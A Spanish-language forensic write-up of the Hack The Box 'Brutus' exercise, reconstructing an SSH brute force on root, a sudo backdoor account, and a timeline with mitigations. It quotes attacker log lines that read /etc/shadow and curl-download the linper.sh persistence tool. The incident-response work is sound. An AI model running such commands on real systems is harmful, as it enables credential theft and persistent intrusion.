# Brutus · Hack The Box (Sherlock, DFIR)

**Dificultad:** Very Easy · **Sistema:** Linux (servidor Confluence) · **Categoría:** Sherlock (análisis forense, contenido retirado)
**Autor:** Javier Jiménez Pérez · **Fecha:** 4 de diciembre de 2026
**Incidente:** acceso por SSH mediante fuerza bruta contra `root`, creación de una cuenta con `sudo` para mantener el acceso y descarga de una herramienta de persistencia

---

## 1. Resumen para no técnicos

Brutus no es una máquina que se ataca: es la **investigación de una intrusión ya ocurrida**. Se parte de los registros de un servidor y hay que reconstruir qué hizo el atacante. Probó contraseñas contra el acceso remoto (SSH) hasta acertar la de la cuenta de administrador (`root`), creó una cuenta nueva con permisos de administrador para poder volver aunque le cerraran la primera, leyó el fichero donde se guardan las contraseñas cifradas y descargó una herramienta para dejar más accesos ocultos.

- **Qué encontré:** una secuencia completa de intrusión, desde la fuerza bruta hasta la persistencia, en unos 8 minutos.
- **Qué riesgo supone:** control total del servidor, robo de credenciales y acceso duradero para el atacante.
- **Cómo se evita:** impedir que `root` entre por SSH con contraseña, usar claves, limitar el acceso por red y vigilar la creación de cuentas y el uso de `sudo`.

## 2. Datos del ejercicio

| Elemento | Valor |
|---|---|
| Plataforma | Hack The Box · Sherlocks |
| Reto | Brutus (Very Easy, DFIR) |
| Artefactos | `auth.log`, `wtmp`, `utmp.py` (parser incluido en el reto) |
| Herramientas | PowerShell (`Select-String`), Python 3 |
| Resultado | 8 de 8 tareas resueltas |

## 3. Metodología

1. Medir los fallos de autenticación por IP y por usuario para identificar el ataque.
2. Buscar los accesos correctos para saber qué cuenta cayó y cuándo.
3. Contrastar con `wtmp`, que registra los logins con terminal y no depende de `auth.log`.
4. Buscar altas de usuarios, cambios de grupos y comandos con `sudo` para ver la persistencia.
5. Ordenar los hechos en una cronología y mapearlos a MITRE ATT&CK.

## 4. Los artefactos

- **`auth.log`:** el registro de autenticación de Linux, en texto. Contiene los intentos de acceso, las sesiones, las altas de usuarios y los comandos ejecutados con `sudo`.
- **`wtmp`:** el historial de logins del sistema, en binario (registros de 384 bytes con tipo, usuario, terminal, IP y hora). Se usa para contrastar `auth.log`.

El `utmp.py` del reto convierte `wtmp` a texto, pero usa la hora local. Yo parseé los campos directamente en UTC para evitar desfases:

```python
r = b[o:o+384]
user = r[44:76]; host = r[76:332]
sec, usec = struct.unpack('<LL', r[340:348])
```

## 5. Enumeración: el ataque de fuerza bruta

Fallos de contraseña por IP y por usuario:

```powershell
Select-String "Failed password" auth.log | % { if ($_ -match 'from ([\d\.]+) port') { $matches[1] } } | Group-Object | Sort Count -Desc
```
```
Count Name
----- ----
   48 65.2.161.68
```

Todos los fallos vienen de una sola IP, **65.2.161.68**, y se reparten entre cinco cuentas:

| Cuenta atacada | Intentos |
|---|---|
| `server_adm` | 12 |
| `svc_account` | 11 |
| `admin` | 10 |
| `backup` | 9 |
| `root` | 6 |

Las 48 tentativas ocurren en unos 10 segundos (06:31:31 – 06:31:41), con muchas conexiones en paralelo: es una herramienta automática, no una persona.

## 6. Explotación: el acceso

```powershell
Select-String "Accepted" auth.log
```
```
06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
```

- **06:31:40:** primer acierto de `root`. La sesión dura menos de un segundo: solo comprueba que la contraseña es válida.
- **06:32:44:** segundo login, con terminal (`pts/1`), que es el acceso manual. `wtmp` lo registra a las **06:32:45**, un segundo más tarde, porque anota la hora al abrirse la sesión. Es el valor que hay que usar cuando la pregunta se refiere a `wtmp`.
- La sesión de este login es la **nº 37** (`New session 37 of user root`).

La IP `203.101.190.9` aparece en `wtmp` desde enero como acceso habitual de `root`. No es del atacante.

## 7. Persistencia y escalada

```
06:34:18 groupadd: new group: name=cyberjunkie, GID=1002
06:34:18 useradd: new user: name=cyberjunkie, UID=1002, shell=/bin/bash
06:35:15 usermod: add 'cyberjunkie' to group 'sudo'
```

El atacante crea la cuenta `cyberjunkie` y la mete en el grupo `sudo`. Así, aunque se cierre `root`, tiene otra puerta con privilegios. Técnica MITRE: **T1136.001** (Create Account: Local Account).

La primera sesión de `root` termina a las 06:37:24 (`Disconnected from user root`). Diez segundos después entra con la cuenta nueva (sesión 49):

```
06:37:34 Accepted password for cyberjunkie from 65.2.161.68
06:37:57 sudo: cyberjunkie : COMMAND=/usr/bin/cat /etc/shadow
06:39:38 sudo: cyberjunkie : COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

- `cat /etc/shadow`: lectura del fichero de hashes de contraseñas, para intentar romperlas fuera del servidor.
- `curl` de `linper.sh`: descarga de una herramienta pública de persistencia en Linux.

## 8. Cronología (UTC, 06/03/2024)

| Hora | Evento |
|---|---|
| 06:19:54 | Login legítimo de `root` desde `203.101.190.9` |
| 06:31:31 – 06:31:41 | Fuerza bruta desde `65.2.161.68` (48 fallos, 5 cuentas) |
| 06:31:40 | Primer acierto de `root` |
| 06:32:44 | Login manual de `root` (sesión 37, terminal pts/1) |
| 06:34:18 | Creación de `cyberjunkie` |
| 06:35:15 | `cyberjunkie` añadido a `sudo` |
| 06:37:24 | Cierra la sesión de `root` |
| 06:37:34 | Login de `cyberjunkie` (sesión 49) |
| 06:37:57 | Lectura de `/etc/shadow` |
| 06:39:38 | Descarga de `linper.sh` |

## 9. Impacto y riesgo

| Aspecto | Valoración |
|---|---|
| Confidencialidad | **Alta**: acceso como `root` y lectura de los hashes de contraseñas. |
| Integridad | **Alta**: el atacante puede modificar cualquier cosa y ha creado una cuenta propia. |
| Disponibilidad | Media: no hay indicios de borrado, pero con `root` es posible. |
| Facilidad de explotación | Alta: bastó con adivinar una contraseña de `root` expuesta a internet. |
| Detección | Posible con `auth.log`, pero solo si alguien lo revisa o se alerta de él. |

Mapeo MITRE ATT&CK (propuesto por mí a partir de la actividad observada):

| Táctica | Técnica |
|---|---|
| Credential Access | T1110 Brute Force |
| Initial Access | T1078 Valid Accounts |
| Persistence | T1136.001 Create Account: Local Account |
| Privilege Escalation | T1548.003 Sudo and Sudo Caching |
| Credential Access | T1003.008 /etc/passwd and /etc/shadow |
| Command and Control | T1105 Ingress Tool Transfer |

## 10. Mitigación (antes → después)

**Antes** (configuración vulnerable, en `sshd_config`):
```
PermitRootLogin yes
PasswordAuthentication yes
```

**Después:**

1. **Prohibir el login de `root` y las contraseñas por SSH.**
```
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
```
2. **Limitar quién puede conectar:** SSH solo desde una VPN o desde direcciones concretas, y `fail2ban` o límite de intentos.
3. **Detectar:** alertas ante `useradd`, `usermod -aG sudo` y comandos `sudo` inusuales, y enviar `auth.log` a un SIEM para que no dependa de la máquina atacada.
4. **Responder:** rotar las credenciales de `root` y de cuentas de servicio (`svc_account`, `backup`), eliminar `cyberjunkie` y buscar otros mecanismos de persistencia.

## 11. Lo que he aprendido

- `auth.log` sirve para algo más que contar fuerza bruta: muestra persistencia, escalada y ejecución de comandos.
- `wtmp` y `auth.log` pueden diferir en un segundo. Hay que citar la fuente que pide la pregunta.
- Al parsear binarios hay que fijar la zona horaria (UTC) para no desfasar la cronología.
- Un acierto tras muchos fallos desde la misma IP es la firma típica de una fuerza bruta.
- Una cuenta nueva con `sudo` es una señal de alarma típica de persistencia.

## 12. Nota sobre el uso de IA

La redacción de este documento se ha apoyado en un asistente de IA (Claude) a partir de mis propios análisis de los logs. Los comandos y sus salidas proceden de mi sesión real; yo los he revisado. Para un informe real habría que verificar cualquier afirmación del asistente contra la fuente (por ejemplo, la documentación de MITRE ATT&CK) y no compartir con la herramienta datos de clientes.

## 13. Referencias

- Hack The Box: [Directrices sobre write-ups](https://help.hackthebox.com/en/articles/5188925-streaming-writeups-walkthrough-guidelines) (solo contenido retirado y Starting Point).
- MITRE ATT&CK: T1110, T1078, T1136.001, T1548.003, T1003.008, T1105.
- `man sshd_config` (opciones `PermitRootLogin`, `PasswordAuthentication`).

> **Aviso:** ejercicio realizado en el laboratorio autorizado de Hack The Box. Las técnicas descritas solo deben usarse sobre sistemas propios o con autorización por escrito del propietario.
